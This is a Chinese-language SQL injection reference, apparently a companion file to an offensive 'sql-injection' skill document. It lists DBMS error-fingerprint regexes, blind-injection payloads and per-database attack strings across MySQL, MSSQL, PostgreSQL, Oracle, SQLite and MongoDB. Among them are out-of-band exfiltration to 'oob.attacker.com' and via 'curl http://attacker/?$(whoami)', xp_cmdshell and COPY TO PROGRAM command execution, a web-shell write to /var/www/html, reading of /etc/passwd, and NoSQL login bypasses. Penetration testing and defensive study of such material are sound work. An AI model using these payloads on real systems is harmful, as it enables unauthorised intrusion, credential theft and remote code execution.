# SQL 注入探测与判定

本文件是 [sql-injection SKILL.md](../SKILL.md) 的注入点定位、类型判定、跨 DBMS payload 差异细节。

## 1. 注入点指纹（快速判断"可能有注入"）

### 报错指纹正则
应用把 SQL 报错裸回显时，以下正则判定 DBMS：
```text
MySQL:        /SQL syntax.*MySQL|Warning.*mysql_|MySQLSyntaxErrorException|check the manual that corresponds to your MySQL/i
PostgreSQL:   /PostgreSQL.*ERROR|PSQLException|valid PostgreSQL JDBC|org.postgresql.util.PSQLException/i
MSSQL:        /Microsoft SQL Native Client.*error|OLE DB.*SQL Server|SQLServer JDBC Driver|\[SQL Server\]|Unclosed quotation mark after the character string/i
Oracle:       /ORA-\d{5}|Oracle error|OracleException|quoted string not properly terminated/i
SQLite:       /SQLite\/JDBCDriver|sqlite3.OperationalError|SQLITE_ERROR|System.Data.SQLite.SQLiteException/i
DB2:          /DB2 SQL error|SQLCODE=/i
```

### 通用异常信号
- 加 `'` 后：500 / 404 / 302 / 内容突变 / 不同报错页
- 加 `%27`（URL 编码后）相同异常 → 确认 `'` 进了查询
- 双写 `''`（转义）后异常消失 → 应用层未转义，确认可注入

## 2. 盲注判定矩阵（不回显不报错）

| 手法 | payload（MySQL） | 判定 |
|---|---|---|
| 布尔 | `id=1 AND 1=1--` vs `id=1 AND 1=2--` | 内容/长度差异 |
| 布尔（报错吞） | `id=1 AND SUBSTR(user(),1,1)='r'--` | 命中=正常页，不命中=异常页 |
| 时间 | `id=1 AND SLEEP(5)--` | 响应延迟 ≥5s |
| 时间（无 SLEEP） | `id=1 AND BENCHMARK(5000000,MD5(1))--` | 延迟明显 |
| OOB DNS | `id=1 AND LOAD_FILE(CONCAT('\\\\',(SELECT version()),'.oob.attacker.com\\a'))` | DNS 回连（Windows UNC，MySQL） |
| OOB HTTP（PG） | `; COPY (SELECT version()) TO PROGRAM 'curl http://attacker/?$(whoami)';--` | HTTP 回连 |

**布尔盲注二分法拆数据**：`SUBSTR((SELECT pwd FROM users LIMIT 1),N,1)>'M'` 逐字符二分。

## 3. 各 DBMS 关键 payload 差异

### MySQL
```text
联合:       UNION SELECT 1,2,3--
报错:       extractvalue(1,concat(0x7e,version()))
堆叠(默认禁): ; SELECT ...  (mysqli_query 不支持，PDO/mysqli_multi_query 可)
写文件:     SELECT 'shell' INTO OUTFILE '/var/www/html/x.php'
version():  5.7 / 8.0
注释:       --  /  #  /  /*! ... */
```

### MSSQL
```text
联合:       UNION SELECT 1,2,3--
堆叠:       ; EXEC xp_cmdshell 'whoami'    (默认禁，sp_configure 开)
报错:       convert(int,@@version)
注释:       --
version:    @@version
提权直通车:  xp_cmdshell → 直接 RCE
```

### PostgreSQL
```text
联合:       UNION SELECT 1,2,3--
堆叠:       ; COPY (SELECT 1) TO '/tmp/x'   (默认开堆叠)
版本:       version()
文件读:     pg_read_file('/etc/passwd')
RCE:        ; COPY (SELECT '') TO PROGRAM 'id';--   (直接命令执行)
注释:       --
```

### Oracle
```text
联合:       UNION SELECT NULL,NULL,NULL FROM dual   (必须 FROM dual)
报错:       CTXSYS.DRITHSX.SN(1,(SELECT user FROM dual))
版本:       SELECT banner FROM v$version
RCE:        DBMS_JAVA.RUNJAVA / 外部过程（难）
时间:       DBMS_LOCK.SLEEP(5)（需权限）
注释:       --
Union 必须列数+类型严格匹配（`NULL` 探列）
```

### SQLite
```text
联合:       UNION SELECT 1,2,3
版本:       sqlite_version()
文件读:     readfile('/etc/passwd')   (需扩展)
堆叠:       不支持
注释:       --  /  /**/
常用于移动 App / 本地存储
```

### NoSQL（MongoDB）
```text
登录绕过:   {"username":"admin","password":{"$ne":""}}
全量:       {"username":{"$gt":""}}
布尔:       {"$where":"this.password.length>"3"}
JS 注入:    {"$where":"function(){return this.username=='admin'}"}
```

## 4. 注入点定位清单

除了 URL 参数，高频遗漏的注入点：
- HTTP Header: `User-Agent` / `Referer` / `X-Forwarded-For` / `X-Real-IP` / `Cookie` / `Authorization`（Bearer token 内）
- JSON body：键名固定试值注入、嵌套 `{"a":{"b":"*"}}`
- XML body：`<user>*</user>`
- 路径参数：`/api/user/1` → `/api/user/1'`，`rest` 路由常用 `@PathVariable` 拼接
- 排序/分页：`?sort=name` → `name,(SELECT...)`，`ORDER BY` 注入高发
- 二次解码：URL 双重编码 `%2527`→`%27`→`'`，WAF 解一次、应用解二次
- like 模糊查询：`?q=test'--`，`WHERE name LIKE '%test'`

## 5. 二阶注入

输入时被转义存库，输出时拼到另一条查询触发：
- 注册用户名 `admin'--`，存库正常；后台管理页 `WHERE user='admin'--'` 触发
- sqlmap：`--second-order="http://t/admin/users"` 指定响应页判定
- 手工：输入 `test' AND extractvalue(...) --`，看 profile/admin 页是否报错
